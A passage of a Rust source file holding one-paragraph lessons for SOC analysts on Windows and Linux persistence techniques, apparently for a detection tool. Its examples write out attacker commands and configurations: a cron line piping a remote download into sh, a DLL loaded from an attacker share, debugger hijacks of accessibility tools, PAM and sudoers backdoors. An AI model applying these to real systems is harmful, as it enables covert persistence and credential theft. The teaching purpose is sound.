//! Each lesson in short, and an example. Written for a junior SOC analyst:
//! somebody who knows what a process, a DLL and a logon are and has not met
//! this technique yet. The mechanism said directly, with no comparisons to
//! everyday objects. By the title of the lesson: (title, in short, an example).

pub(super) const PLAIN: &[(&str, &str, &str)] = &[
    // ───────────────────────────── Windows ─────────────────────────────
    (
        "Registry Run key",
        r#"A registry key whose values are command lines that Explorer starts at every logon. It is the most common autostart location on Windows, for legitimate software and for malware alike."#,
        r#"OneDrive and Teams register themselves here to start with the session. An attacker adds one more value, for instance `Updater` = `C:\Users\Public\u.exe`, and it runs at every logon of that user."#,
    ),
    (
        "Registry RunOnce key",
        r#"Same idea as the Run key, but each value is executed at the next logon and then deleted. It is meant for finishing an installation after a reboot."#,
        r#"An installer that says "restart to finish" leaves a line here to complete the job after the reboot. Malware can leave a line too, and write it again every time it runs, so "once" becomes "every time"."#,
    ),
    (
        "Registry RunEx key",
        r#"A legacy variant of the Run key in which the commands are grouped under numbered sub-keys. Windows still processes it at logon, and almost no current software uses it."#,
        r#"Almost nothing uses it today, which is why it is attractive: a program listed here starts at logon exactly like one in Run, in a place few people look."#,
    ),
    (
        "Registry RunOnceEx key",
        r#"A legacy single-run key processed at the next administrator logon. Besides command lines it can load a DLL directly, including one named under its `Depend` sub-key."#,
        r#"Old installers used it to register their components after a reboot. An attacker names a DLL under `Depend` and Windows loads it at the next administrator logon, with no program of theirs ever being started."#,
    ),
    (
        "Image File Execution Options: the debugger of a program",
        r#"A per-executable registry setting that tells Windows to launch a debugger in place of the program. Whatever is set as the debugger runs every time that executable is started, and no file is replaced."#,
        r#"The classic: `sethc.exe` (the Sticky Keys helper you get by pressing Shift five times) is given `cmd.exe` as its debugger. From then on, five presses of Shift at the logon screen open a console with full rights, without any password."#,
    ),
    (
        "Language DLLs of the search indexer",
        r#"Windows Search loads a word-breaker and a stemmer DLL for each language it indexes. Two registry values override the path of those DLLs, so the indexer, which runs as SYSTEM, loads whatever they point to."#,
        r#"If the override for English points at `C:\ProgramData\wb.dll`, the indexing service loads that file, with the highest rights on the machine, the next time it reads an English document."#,
    ),
    (
        "AeDebug: the debugger of a crash",
        r#"The just-in-time debugger Windows launches when a process crashes with an unhandled exception. It is a command line in the registry, and with `Auto` set it runs without prompting."#,
        r#"On a developer workstation the value points at the Visual Studio debugger. If it is set to `C:\Temp\x.exe` with `Auto` = 1, every unhandled crash of any process runs that file, and an attacker can crash a process deliberately to trigger it."#,
    ),
    (
        "Windows Error Reporting: the debugger of a hang",
        r#"The debugger Windows Error Reporting launches when an application stops responding. Like AeDebug, it is a command line in the registry that runs when the condition is met."#,
        r#"Nothing is set here on a normal PC. With `Debugger` = `C:\Users\Public\h.exe`, that file runs each time an application stops responding."#,
    ),
    (
        "Command Processor AutoRun",
        r#"A registry value holding a command that `cmd.exe` executes every time it starts, before the command it was asked to run. It affects interactive consoles and every script or program that calls `cmd /c`."#,
        r#"A developer might use it to load shortcuts for their console. An attacker sets it to start their program, and it then runs not only when you open a console but each time any installer or script uses `cmd` behind the scenes."#,
    ),
    (
        "The Load and Run values of the Windows key",
        r#"Two per-user registry values inherited from `win.ini` that still start a program at logon. They sit outside the usual Run keys, so they are easy to overlook."#,
        r#"No modern software uses them. `Load` = `C:\Users\ana\AppData\Roaming\svc.exe` starts that file at each of Ana's logons, and writing it needs no administrator rights."#,
    ),
    (
        "Winlogon Userinit",
        r#"The value that tells Winlogon what to run right after a user authenticates. It is a comma-separated list, and every entry on it is executed for every user who logs on."#,
        r#"Normally it holds one entry: `userinit.exe,`. Add a second after the comma (`userinit.exe,C:\ProgramData\x.exe`) and that program starts for every person who logs on, before they even see the desktop."#,
    ),
    (
        "Winlogon Shell",
        r#"The value that defines the user's shell, normally `explorer.exe`. Winlogon starts whatever it lists, so an extra entry runs at every logon alongside the desktop."#,
        r#"It should say `explorer.exe` and nothing else. `explorer.exe, C:\ProgramData\s.exe` gives you your normal desktop and quietly starts a second program at every logon."#,
    ),
    (
        "Windows Terminal started at logon",
        r#"Windows Terminal can launch at logon, and when it does it executes the command line of its default profile. Both settings live in a JSON file in the user's profile."#,
        r#"Users who work in the console enable it to have a shell open at logon. If the default profile's command becomes `powershell -w hidden -c ...`, that command runs at each logon inside a window that looks legitimate."#,
    ),
    (
        "AppCertDlls",
        r#"A registry key listing DLLs that Windows loads into every process that calls the process-creation APIs. One entry gives code execution inside nearly every process on the host."#,
        r#"The list is empty on a clean Windows. One entry pointing at `C:\Windows\Temp\c.dll` means that file is loaded inside the browser, Office, the console: nearly everything that starts another program."#,
    ),
    (
        "App Paths",
        r#"A registry table that maps an executable name to its full path, used when a program is started by name through the shell. Changing an entry redirects that name to another binary."#,
        r#"It is why typing `winword` in the Run box opens Word. If the entry for `chrome.exe` points at `C:\Users\Public\chrome.exe`, shortcuts and links that ask for Chrome by name start the impostor."#,
    ),
    (
        "ServiceDll of a service",
        r#"Services hosted by `svchost.exe` are DLLs, and the `ServiceDll` value names the DLL each one loads. Replacing it makes a legitimate, trusted service load attacker code, usually as SYSTEM."#,
        r#"The time service really is `w32time.dll`. Change a service's `ServiceDll` to `C:\ProgramData\w32.dll` and Windows itself loads that file at boot with the highest rights, under the name of a service everybody trusts."#,
    ),
    (
        "Group Policy extension DLL",
        r#"Client-side extensions are DLLs the Group Policy service loads to apply each type of policy. A registered extension is loaded as SYSTEM at boot, at logon and at every background refresh."#,
        r#"Windows ships a couple of dozen of these, all in System32. A new entry whose `DllName` is `C:\ProgramData\gp.dll` gets loaded at boot, at logon and every ninety minutes or so, as SYSTEM."#,
    ),
    (
        "Winlogon mpnotify",
        r#"A Winlogon value naming a program to notify at logon. That program is started by Winlogon and receives the user's credentials in clear text."#,
        r#"Normally the setting does not exist. If it names `C:\Windows\System32\mpn.exe`, that program receives every password typed at the logon screen."#,
    ),
    (
        "Helper DLL of the HTML Help viewer",
        r#"A per-user registry value naming a DLL that `hh.exe` loads whenever a `.chm` help file is opened. It can be set without administrator rights."#,
        r#"With `Location` = `C:\Users\ana\AppData\Local\h.dll`, that file is loaded every time Ana opens a help file. No administrator rights are needed to set it."#,
    ),
    (
        "Startup folder",
        r#"A folder in the Start menu whose contents are opened at logon. It needs no registry change and, for the per-user folder, no administrator rights."#,
        r#"People drop a shortcut to their mail program there. An attacker drops `update.lnk`, a shortcut whose real target is `powershell -w hidden -enc ...`, or simply a `.vbs` or `.exe` file."#,
    ),
    (
        "Scheduled task",
        r#"The Task Scheduler runs a command when a trigger fires: a time, system start, a logon, an event. A task defines what runs, when, and under which account, often SYSTEM."#,
        r#"Chrome uses one to check for updates. An attacker creates one called `GoogleUpdateTaskMachineCore2` that runs `C:\Users\Public\g.exe` every hour as SYSTEM: a name that looks right, a program that is not."#,
    ),
    (
        "WMI event subscription",
        r#"A persistent WMI subscription ties an event filter (a WQL query) to a consumer that runs a command or a script. It is stored in the WMI repository, not in the registry or the file system locations analysts usually check."#,
        r#"An attacker registers "when the system has been up for four minutes, run this PowerShell command". After every reboot the command runs as SYSTEM, started by Windows itself, with no file on disk to find."#,
    ),
    (
        "Windows service",
        r#"A program the Service Control Manager starts in the background, typically at boot and as SYSTEM, with no user logged on. Creating a service requires administrator rights and is logged as event 7045."#,
        r#"An attacker with administrator rights runs `sc create WinUpdateSvc binPath= C:\ProgramData\w.exe start= auto`. The name imitates a Windows component; the program starts at every boot with the highest rights on the machine. Remote-execution tools leave services with random names such as `KgXItsbK`."#,
    ),
    (
        "UserInitMprLogonScript",
        r#"A per-user environment value naming a logon script that `userinit.exe` runs when the session starts. It can be set without administrator rights."#,
        r#"Rare in real life. `UserInitMprLogonScript` = `C:\Users\ana\AppData\Roaming\l.bat` runs that batch file at each of Ana's logons, and she (or malware running as her) can set it without being an administrator."#,
    ),
    (
        "Hijack of the HTML Help control",
        r#"A COM hijack of the HTML Help control (`hhctrl.ocx`): the registry entry that locates it is redirected to another DLL, which is then loaded whenever a program displays help."#,
        r#"It should lead to `hhctrl.ocx` in System32. If the user's registry redirects it to `C:\Users\ana\AppData\hh.dll`, pressing F1 in many programs loads that file."#,
    ),
    (
        "AppInit_DLLs",
        r#"A registry value listing DLLs that are loaded into every process that loads `user32.dll`, which is nearly every GUI process. It is ignored when Secure Boot is enabled."#,
        r#"Old mouse and antivirus software used it. `AppInit_DLLs` = `C:\Windows\Temp\a.dll` with loading enabled puts that file inside the browser, the mail client, Explorer. Modern PCs with Secure Boot ignore the list."#,
    ),
    (
        "LSA packages",
        r#"DLLs loaded by `lsass.exe` at boot: authentication packages, security packages and password filters. Code loaded there runs as SYSTEM and has access to credentials, including clear-text passwords at password changes."#,
        r#"Windows lists its own (`kerberos`, `msv1_0`…). Adding `mimilib` makes Windows load `mimilib.dll` at boot inside the password process, where it can write down every password in clear text."#,
    ),
    (
        "BootExecute",
        r#"Native programs the Session Manager runs early in the boot, before services and before any security product starts. The default entry is the disk check, `autocheck autochk *`."#,
        r#"The normal content is `autocheck autochk *`. A second entry runs that program at every boot, as SYSTEM, before the antivirus has started."#,
    ),
    (
        "Active Setup",
        r#"A mechanism that runs a command once per user at logon, by comparing a component list in HKLM with what the user's hive records as done. A new component runs for every user who logs on."#,
        r#"Browsers used it to create each user's profile. An attacker adds a component whose `StubPath` is `C:\ProgramData\s.exe`: every user who logs on runs it once, and bumping the version number makes everybody run it again."#,
    ),
    (
        "Screensaver",
        r#"The screensaver is an ordinary executable with a `.scr` extension, named in the user's registry and started after the idle timeout. Any program can be put in its place."#,
        r#"The setting names `C:\Users\ana\AppData\s.scr` with a one-minute wait: every time the session is idle for a minute, that program runs under her account."#,
    ),
    (
        "Silent process exit monitor",
        r#"A debugging feature that starts a monitor process when a chosen executable exits. The monitor is launched by the error reporting service, as SYSTEM."#,
        r#"Set for `notepad.exe` with the watcher `C:\Temp\m.exe`: each time anybody closes Notepad, that file is started by Windows, with SYSTEM rights."#,
    ),
    (
        "COM object hijacking",
        r#"COM classes are resolved through the registry, and the per-user hive (HKCU) takes precedence over HKLM. Registering a CLSID under HKCU makes a legitimate process load the attacker's DLL in place of the real component, with no administrator rights."#,
        r#"Explorer loads dozens of these blocks at logon. An attacker copies the code number of one into the user's table and points it at `C:\Users\ana\AppData\Roaming\x.dll`: Explorer loads their file at every logon, and nothing new appears in any startup list."#,
    ),
    (
        "Print monitor",
        r#"A DLL the print spooler loads to communicate with a port type. Registered monitors are loaded by `spoolsv.exe` at boot, as SYSTEM."#,
        r#"Real ones belong to Windows or to your printer's driver. A monitor called `Local Port 2` with the driver `lp2.dll` makes the print service load that file from System32 at every boot, as SYSTEM."#,
    ),
    (
        "Time provider",
        r#"A DLL the Windows Time service loads to obtain or serve time. A registered and enabled provider is loaded when the service starts."#,
        r#"Windows has two, both `w32time.dll`. A third one with `DllName` = `C:\ProgramData\tp.dll` is loaded by the time service at boot."#,
    ),
    (
        "Netsh helper DLL",
        r#"`netsh.exe` loads the helper DLLs listed in the registry each time it runs. Persistence depends on something calling netsh, which VPN clients and administration scripts do regularly."#,
        r#"After `netsh add helper C:\ProgramData\n.dll`, that file is loaded every time netsh is used, and VPN clients and admin scripts use it all the time."#,
    ),
    (
        "PowerShell profile",
        r#"A script PowerShell executes at start-up unless it is launched with `-NoProfile`. It runs with the rights of whoever opens the console, which is often an administrator."#,
        r#"Administrators keep aliases and functions in theirs. An attacker adds one line at the end that downloads and runs a script; the next time the admin opens PowerShell, it runs with the admin's rights."#,
    ),
    (
        "Run key of the Explorer policies",
        r#"A Run key under the Policies branch of the registry, intended to be populated through Group Policy. Explorer processes it at logon like the standard Run key."#,
        r#"A company may use it to start its inventory agent on every PC. An entry that no company policy explains, such as `C:\Users\Public\p.exe`, starts at each logon just the same."#,
    ),
    (
        "Startup folder pointed somewhere else",
        r#"The location of the Startup folder is itself a registry value. Changing it makes Windows execute the contents of another folder at logon, while the real Startup folder stays clean."#,
        r#"If `Startup` is changed to `C:\ProgramData\cache`, every file in that folder starts at logon, while the real Startup folder still looks clean."#,
    ),
    (
        "ShellServiceObjectDelayLoad",
        r#"A registry key listing COM objects that Explorer loads when the desktop starts. Each value is a CLSID that resolves to a DLL."#,
        r#"An entry that leads to `C:\ProgramData\tray.dll` is loaded inside Explorer at each logon."#,
    ),
    (
        "Security support provider",
        r#"An SSP is a DLL implementing an authentication protocol. The ones listed in the registry are loaded into the security subsystem at boot and can see the credentials they process."#,
        r#"Windows' own are `credssp.dll` and `schannel.dll`. An extra name on the list is loaded at boot as SYSTEM and can record credentials as they are used."#,
    ),
    (
        "Winlogon notification package",
        r#"On Windows XP and Server 2003, DLLs registered here were loaded by Winlogon and notified of logon, logoff and lock events. Windows Vista and later ignore the key."#,
        r#"On an old server, a package with `DllName` = `nt32.dll` was loaded at boot and told about every logon. On Windows 10 or 11 the same entry does nothing, but shows somebody tried."#,
    ),
    (
        "Network provider",
        r#"A DLL that lets Windows authenticate to another network at logon. Each registered provider is passed the user name and the clear-text password at every logon and password change."#,
        r#"VPN and file-sharing clients install real ones. An attacker registers a provider `logincontroll` whose library saves each name and password to a file as people log on."#,
    ),
    (
        "Credential provider",
        r#"Credential providers are the COM components behind the tiles of the logon screen. They are loaded by `LogonUI.exe` as SYSTEM and handle whatever the user types."#,
        r#"Fingerprint readers and two-factor products add their own. A rogue provider looks like the normal password box, and keeps a copy of every password."#,
    ),
    (
        "Programs started with a Remote Desktop session",
        r#"Registry values that name programs started with every Remote Desktop session. The default content is `rdpclip`; anything added runs for each user who connects."#,
        r#"Normally the list has just `rdpclip` (the shared clipboard). Add `C:\ProgramData\r.exe` and it starts for every administrator who connects to the server."#,
    ),
    (
        ".NET profiler and AppDomainManager",
        r#"Environment variables that make the .NET runtime load a profiler DLL, or a custom AppDomainManager assembly, into every .NET process. Set at user level, they need no administrator rights."#,
        r#"Monitoring products use it. With the profiler variables pointing at `C:\Users\ana\AppData\p.dll`, that file is loaded inside every .NET program Ana runs, including admin tools started elevated."#,
    ),
    (
        "COM TreatAs redirect",
        r#"A `TreatAs` key redirects one COM class to another: a request for the first CLSID is served by the second. It is a less obvious form of COM hijacking."#,
        r#"Software uses it when a new version replaces an old component. An attacker forwards a block Explorer always loads to one of their own, and their library loads at each logon."#,
    ),
    (
        "Group Policy script",
        r#"Scripts that Group Policy runs at startup and shutdown (as SYSTEM) and at logon and logoff (as the user). They can come from a domain policy or from the local policy of the host."#,
        r#"Companies use logon scripts to map network drives. A startup script added to the local policy, `C:\Windows\System32\GroupPolicy\Machine\Scripts\Startup\s.ps1`, runs at every boot as SYSTEM."#,
    ),
    (
        "File association hijack",
        r#"The registry defines the command used to open each file type. Changing that command for a common type, or for executables themselves, runs another program every time a file of that type is opened."#,
        r#"Opening a `.txt` normally starts Notepad. If the row for text files becomes `C:\ProgramData\n.exe "%1"`, that program runs each time someone opens a text file, and then shows the file so nothing seems wrong."#,
    ),
    (
        "Office add-in",
        r#"Add-ins registered for an Office application are loaded each time that application starts. Per-user registration needs no administrator rights."#,
        r#"A PDF product adds a "Save as PDF" button this way. An attacker registers an add-in that points at `C:\Users\ana\AppData\Roaming\Microsoft\AddIns\a.xll`: it loads each time Ana opens Excel."#,
    ),
    (
        "Shell extension or Browser Helper Object",
        r#"COM components that extend Explorer: context-menu handlers, icon overlays, property sheets. Explorer loads them in-process, some at logon and others when a folder or menu is opened."#,
        r#"Dropbox's green ticks and 7-Zip's menu entries are shell extensions. A malicious one is loaded inside Explorer every time the user logs on or opens a folder."#,
    ),
    (
        "Failure command of a service",
        r#"A recovery setting of a service: a command the Service Control Manager runs as SYSTEM when the service fails. Combined with a way to crash the service, it gives execution on demand."#,
        r#"Hardly any software uses it. An attacker sets the print spooler's failure command to `C:\ProgramData\f.exe` and then makes the spooler crash whenever they want that program run as SYSTEM."#,
    ),
    (
        "Shell of Safe Mode with Command Prompt",
        r#"The program Windows starts in place of the desktop in Safe Mode with Command Prompt. Security products usually do not load in Safe Mode."#,
        r#"It should be `cmd.exe`. Some ransomware changes it and forces a restart into Safe Mode, because security software does not run there."#,
    ),
    (
        "Browser extension",
        r#"Code that runs inside the browser with the permissions it declares, potentially including access to every page, cookies and requests. It can be sideloaded or force-installed by policy."#,
        r#"An ad blocker is an extension. So is a fake "PDF converter" installed from outside the store that reads your mail and banking pages; a policy can even force it in so you cannot remove it."#,
    ),
    (
        "Application shim database",
        r#"The compatibility framework applies fixes (shims) from installed databases when a matching program starts. A shim can inject a DLL into that program or redirect it to another executable."#,
        r#"Companies with twenty-year-old software use them. An attacker installs a fix for `chrome.exe` that loads their DLL every time the browser starts."#,
    ),
    (
        "Print processor",
        r#"A DLL the print spooler uses to process print jobs. Registered processors are loaded by `spoolsv.exe` at boot, as SYSTEM."#,
        r#"Windows has one, `winprint`. A second processor whose driver is `pp.dll` is loaded by the spooler at each boot, as SYSTEM."#,
    ),
    (
        "Telemetry controller command",
        r#"The Compatibility Appraiser scheduled task runs daily as SYSTEM and executes the commands registered under the TelemetryController key. The parent process is a signed Microsoft binary."#,
        r#"A new entry with `Command` = `C:\ProgramData\t.exe` is run every day by a Microsoft-signed program, as SYSTEM: it looks like Windows doing its housekeeping."#,
    ),
    (
        "Other programs Winlogon starts",
        r#"Additional Winlogon values (`Taskman`, `AppSetup`, `GinaDLL` and others) that can name a program or DLL started around logon. Most are legacy and normally empty."#,
        r#"They are normally empty. `Taskman` = `C:\ProgramData\tm.exe` starts that program with the session on systems that still honour the value."#,
    ),
    (
        "Plugin DLL of a server role",
        r#"Registry values that make a server role load a DLL: the DNS server's `ServerLevelPluginDll`, and directory-service extensions loaded by `lsass.exe` on a domain controller."#,
        r#"A well-known attack: a member of the DnsAdmins group runs `dnscmd /config /serverlevelplugindll \\attacker\share\x.dll`, and the DNS service of the domain controller loads that file as SYSTEM at its next start."#,
    ),
    (
        "Winsock autodial DLL",
        r#"A registry value naming a helper DLL that Winsock loads into processes that use the network. The default is `rasadhlp.dll`."#,
        r#"It should be `rasadhlp.dll`. Changed to `C:\ProgramData\ras.dll`, that file ends up inside the browser, the mail client and every other program that connects anywhere."#,
    ),
    (
        "AMSI provider",
        r#"AMSI providers are DLLs loaded into every process that uses the Antimalware Scan Interface: PowerShell, the script hosts, Office with macros. Normally only the installed antivirus registers one."#,
        r#"Windows Defender registers one. A second provider that belongs to no installed antivirus is loaded every time PowerShell starts."#,
    ),
    (
        "Office Test DLL",
        r#"A registry key left over from Microsoft's internal testing: if it names a DLL, every Office application loads it at start-up. Under HKCU it needs no administrator rights."#,
        r#"The key does not exist on any normal PC. Created with the value `C:\Users\ana\AppData\o.dll`, that file loads each time Ana opens Word, Excel or Outlook, and she needs no administrator rights to create it."#,
    ),
    (
        "Outlook home page or macro",
        r#"An Outlook folder can be given a home page: a URL rendered in place of the message list, able to run script with access to Outlook. A separate value forces Outlook to load its VBA project at start-up."#,
        r#"An attacker with stolen mailbox credentials sets the Inbox's home page to a page of theirs. The next time the victim opens Outlook, that page runs commands on their PC: no file was ever sent."#,
    ),
    (
        "Boot verification program",
        r#"A registry value naming a program the Service Control Manager starts at boot to validate the start-up. It runs as SYSTEM and is normally not set."#,
        r#"Normally nothing is set. `ImagePath` = `C:\ProgramData\bv.exe` runs that file at each boot, as SYSTEM."#,
    ),
    (
        "Debugger of .NET programs",
        r#"The debugger the .NET runtime launches when a managed application throws an unhandled exception. It is a command line in the registry."#,
        r#"On a PC with Visual Studio it names the Visual Studio debugger. Set to `C:\Temp\d.exe`, that file runs whenever a .NET application fails."#,
    ),
    (
        "Accessibility tool",
        r#"Accessibility tools can be launched from the logon screen, where they run as SYSTEM before anyone authenticates. The registry defines which executable each tool starts."#,
        r#"If the on-screen keyboard's program is changed to `cmd.exe`, anyone who reaches the logon screen, even over Remote Desktop, clicks the accessibility icon and gets a console with full rights and no password."#,
    ),
    (
        "Winsock provider",
        r#"Layered service providers and namespace providers are DLLs inserted into the Winsock stack and loaded into every process that uses sockets, where they can inspect and modify traffic."#,
        r#"Old parental-control and antivirus products installed them. A malicious one sees the pages you load and can inject content into them."#,
    ),
    (
        "Codec or media driver",
        r#"The `Drivers32` key maps audio and video codec identifiers to DLLs. Any process that plays or handles media loads the ones it needs."#,
        r#"A video-codec pack adds entries here. An entry such as `wavemapper` = `C:\ProgramData\wm.dll` gets that file loaded by every program that makes a sound."#,
    ),
    (
        "Font driver",
        r#"A registry key naming font drivers loaded by the Windows graphics subsystem at boot. The only standard entry is the Adobe Type Manager driver."#,
        r#"Only Adobe's old driver (`atmfd.dll`) belongs here. Anything else named on the list is loaded at every boot, deep inside the system."#,
    ),
    (
        "Performance counter DLL",
        r#"A service can expose performance counters through a DLL registered under its `Performance` key. Any process that queries the counters loads that DLL, and monitoring agents often do so as SYSTEM."#,
        r#"Monitoring agents read these counters every few seconds, as SYSTEM. A `Library` set to `C:\ProgramData\perf.dll` is loaded by them each time."#,
    ),
    (
        "Oracle libraries of MSDTC",
        r#"The MSDTC service tries to load three Oracle client DLLs by name when it starts. On hosts without an Oracle client the files do not exist, which makes it a DLL search-order hijack: a file with the right name is loaded."#,
        r#"An attacker copies their own library to `C:\Windows\System32\oci.dll`. The next time the transaction service starts, it loads it, believing it to be Oracle's."#,
    ),
    (
        "Disk Cleanup handler",
        r#"Disk Cleanup loads the COM handlers registered under `VolumeCaches` and can run the commands some of them define. It is triggered manually or by the SilentCleanup scheduled task."#,
        r#"Windows runs Disk Cleanup by itself from time to time. A helper that points at `C:\ProgramData\dc.dll` is loaded each time it does."#,
    ),
    (
        "IIS module",
        r#"IIS loads a list of modules into every worker process (`w3wp.exe`). Each module is a DLL or a .NET class, and it sees every request the server receives. The list is in `applicationHost.config`, and a site can add to it in its own `web.config`. IIS keeps a copy of its configuration each time it changes, and the first copy that has a module says when it was added."#,
        r#"After exploiting a web application, an attacker runs `appcmd install module /name:CacheX /image:C:\ProgramData\iis\cache64.dll`. From then on that DLL runs inside IIS and answers the requests that carry the attacker's password, with no web shell on disk."#,
    ),
    (
        "IIS handler",
        r#"IIS has a list of handlers: each says which requests it answers (a pattern such as `*.aspx`) and what runs for them, a .NET class or a program. The list is in `applicationHost.config`, and a site adds its own in its `web.config`. A handler runs only when a request matches its pattern."#,
        r#"An attacker who can write in the folder of a site adds one line to its `web.config`: requests for `*.png` are answered by the page engine of ASP.NET. They upload `logo.png` with code inside and ask for it: the server runs it as a page."#,
    ),
    (
        "IIS machine key",
        r#"ASP.NET signs the ViewState and the login cookie with two keys. Normally the server generates them and they are not in any file. When they are written in `web.config`, anybody who reads that file can sign requests the server trusts. faramir says that a key is written there and how long it is, not the key."#,
        r#"An attacker exploits a web application and reads its `web.config`, which has a `machineKey` with both keys. The server is patched the next day. The attacker signs a ViewState with the keys and sends it: the server accepts it and runs their code, with no login and no file left on disk."#,
    ),
    (
        "BITS transfer job",
        r#"BITS is the background transfer service used by Windows Update. A job can define a command to run when the transfer completes or fails, and jobs persist across reboots for up to 90 days."#,
        r#"An attacker creates a job that tries to download a file that does not exist and to run `C:\ProgramData\b.exe` on completion or error. The job retries for weeks and runs the program each time, surviving reboots."#,
    ),
    (
        "Deleted registry persistence",
        r#"Deleting a registry key or value only marks its cells as free; the data remains in the hive file until the space is reused. Faramir recovers those cells and maps them back to their original path."#,
        r#"An attacker adds a Run entry, uses it for two days and deletes it before leaving. The live system shows nothing; the freed space still says `Updater` = `C:\Users\Public\u.exe`."#,
    ),
    // ───────────────────────────── Linux ─────────────────────────────
    (
        "Cron job of a user",
        r#"Each user can have a crontab: lines with a schedule and a command, executed by the cron daemon as that user. `@reboot` entries run at every boot."#,
        r#"A backup that runs at 2:00 every night is a cron job. An attacker adds `*/10 * * * * curl -s http://203.0.113.5/a | sh` to the web server's account: every ten minutes the server downloads and runs whatever is published there."#,
    ),
    (
        "System cron job",
        r#"System-wide cron entries in `/etc/crontab` and `/etc/cron.d`. Each line has an extra field with the user to run as, usually root."#,
        r#"Packages drop their files in `/etc/cron.d` (PHP cleans its sessions that way). A new file there with `* * * * * root /usr/local/bin/.x` runs that program every minute as root."#,
    ),
    (
        "Periodic cron script",
        r#"Scripts placed in `/etc/cron.hourly`, `daily`, `weekly` or `monthly` are run as root at that interval. No schedule needs to be written: the folder defines it."#,
        r#"`logrotate` and `man-db` live in `/etc/cron.daily`. A script added there named `logrotate2` runs every day as root and is easy to miss among the legitimate ones."#,
    ),
    (
        "Anacron job",
        r#"anacron runs periodic jobs that were missed while the host was powered off. Its table, `/etc/anacrontab`, defines a period, a delay and a command, run as root."#,
        r#"Laptops use it so the daily jobs still happen. An extra line in `/etc/anacrontab` runs its command as root a few minutes after each start."#,
    ),
    (
        "Job queued with at",
        r#"`at` schedules a command to run once at a given time. Jobs are stored as shell scripts in a spool directory and run as the user who queued them."#,
        r#"An admin schedules a reboot for tonight with it. An attacker queues a job that reconnects to them in one hour, and has the job queue itself again each time it runs."#,
    ),
    (
        "systemd service",
        r#"A unit file that tells systemd what to run (`ExecStart`), as which user, and when. Once enabled it starts at boot, as root unless stated otherwise, and `Restart=always` brings it back if it is killed."#,
        r#"The web server and SSH are services. An attacker writes `/etc/systemd/system/dbus-org.service` with `ExecStart=/usr/bin/.sshd -c` and `Restart=always`, and enables it: their program starts at every boot as root and comes back whenever it is killed."#,
    ),
    (
        "systemd timer",
        r#"A unit that starts a service on a schedule or at an interval. It is systemd's equivalent of cron and is often missed by reviews that only look at crontabs."#,
        r#"The system uses timers to clean temporary files daily. A timer made by hand with `OnUnitActiveSec=5min` starts the attacker's service every five minutes."#,
    ),
    (
        "systemd socket",
        r#"systemd listens on a port or socket and starts the associated service only when a connection arrives. Until then no process is running."#,
        r#"Printing (CUPS) starts this way. An attacker's socket listens on port 4444 and hands a root shell to whoever connects: no process exists until they do."#,
    ),
    (
        "systemd path unit",
        r#"A unit that watches a file or directory and starts a service when it appears or changes."#,
        r#"Used to process files dropped in a spool folder. An attacker sets one to start their service whenever `/tmp/.go` appears: creating an empty file is their trigger."#,
    ),
    (
        "systemd generator",
        r#"Executables in the generator directories are run by systemd early in the boot, and at every configuration reload, as root and before any service."#,
        r#"The system has one that turns `/etc/fstab` into mount instructions. A file dropped in `/etc/systemd/system-generators` runs as root before any service, at every boot."#,
    ),
    (
        "SysV init script",
        r#"The pre-systemd way of starting services: shell scripts in `/etc/init.d` linked into the runlevel directories. systemd still runs them for compatibility."#,
        r#"Older software ships an `/etc/init.d/` script. An attacker adds `/etc/init.d/netlogd`, a few lines that start their program, and links it into the boot sequence."#,
    ),
    (
        "The rc.local script",
        r#"A script executed as root at the end of the boot, kept for local administrator commands. On current distributions it is absent or empty by default."#,
        r#"It used to hold things like "set this network option". One line added, `/usr/local/bin/.upd &`, starts the attacker's program at every boot as root."#,
    ),
    (
        "init replaced on the kernel command line",
        r#"The kernel parameters `init=` and `rdinit=` define the first process to start. Setting them replaces systemd with another program, which runs as PID 1 with root rights."#,
        r#"Normal systems say nothing and get `systemd`. With `init=/usr/local/sbin/i` added to the boot line, the attacker's program runs first, as root, and can then start the real one so everything looks normal."#,
    ),
    (
        "Shell start-up file",
        r#"Files such as `~/.bashrc`, `~/.profile` and `/etc/profile.d/*.sh` are sourced whenever a shell starts or a user logs in, including over SSH. Any command in them is executed as that user."#,
        r#"People put shortcuts such as `alias ll='ls -l'` in `~/.bashrc`. An attacker adds a line that starts their program in the background: it runs each time that user logs in or opens a terminal."#,
    ),
    (
        "SSH authorized key",
        r#"A public key in an account's `authorized_keys` allows login as that account without a password. It executes nothing by itself: it is persistent access that survives a password change."#,
        r#"Admins use keys instead of passwords every day. An attacker appends their own key to `/root/.ssh/authorized_keys`: from then on they can log in as root at any time, and changing root's password does not stop them."#,
    ),
    (
        "AuthorizedKeysCommand of the SSH server",
        r#"An `sshd_config` directive that makes the SSH daemon call a program to obtain the authorised keys of an account, in place of reading `authorized_keys`."#,
        r#"Companies use it to fetch keys from a directory. Pointed at a script that always answers with the attacker's key, every account on the machine accepts that key."#,
    ),
    (
        "ForceCommand of the SSH server",
        r#"An `sshd_config` directive that makes the SSH daemon run a fixed command at login, regardless of what the client requested."#,
        r#"Used to restrict an account to file transfer only. Set to a script that first starts the attacker's program and then the normal shell, every login launches it without the user noticing."#,
    ),
    (
        "SSH rc script",
        r#"`/etc/ssh/sshrc` and `~/.ssh/rc` are executed by the SSH daemon at each login, before the user's shell starts."#,
        r#"The file does not exist by default. `~/.ssh/rc` containing `/tmp/.x &` starts that program each time the user connects."#,
    ),
    (
        "sudo without a password",
        r#"A sudoers rule with `NOPASSWD` lets an account run commands as root without authenticating. Granted to a service account, it turns any compromise of that service into root."#,
        r#"Automation accounts often have such a rule for one command. `www-data ALL=(ALL) NOPASSWD: ALL` makes the web server's account a full administrator: anyone who breaks into the web site is root."#,
    ),
    (
        "sudo defaults changed",
        r#"`Defaults` lines in sudoers change sudo's behaviour globally: authentication, credential caching, which environment variables are preserved, logging."#,
        r#"`Defaults !authenticate` stops sudo from asking for a password at all; `Defaults env_keep += LD_PRELOAD` lets a user slip their own library into commands run as root."#,
    ),
    (
        "PAM pam_exec",
        r#"PAM is the stack of modules every authentication passes through. `pam_exec` runs an external program as part of that stack, as root, and can pass it the password."#,
        r#"A line `auth optional pam_exec.so expose_authtok /usr/local/bin/log.sh` in the SSH chain runs that script at every login and gives it the password the user typed."#,
    ),
    (
        "PAM pam_permit placed to let everybody in",
        r#"`pam_permit` always returns success. Placed at the top of an `auth` stack with a `sufficient` control, authentication succeeds with any password."#,
        r#"With `auth sufficient pam_permit.so` at the top of the SSH chain, any password at all is accepted for any account."#,
    ),
    (
        "PAM module loaded from an unusual path",
        r#"A PAM configuration line can load a module by absolute path. A module outside the system's security directory, or one that no package owns, is not part of the distribution."#,
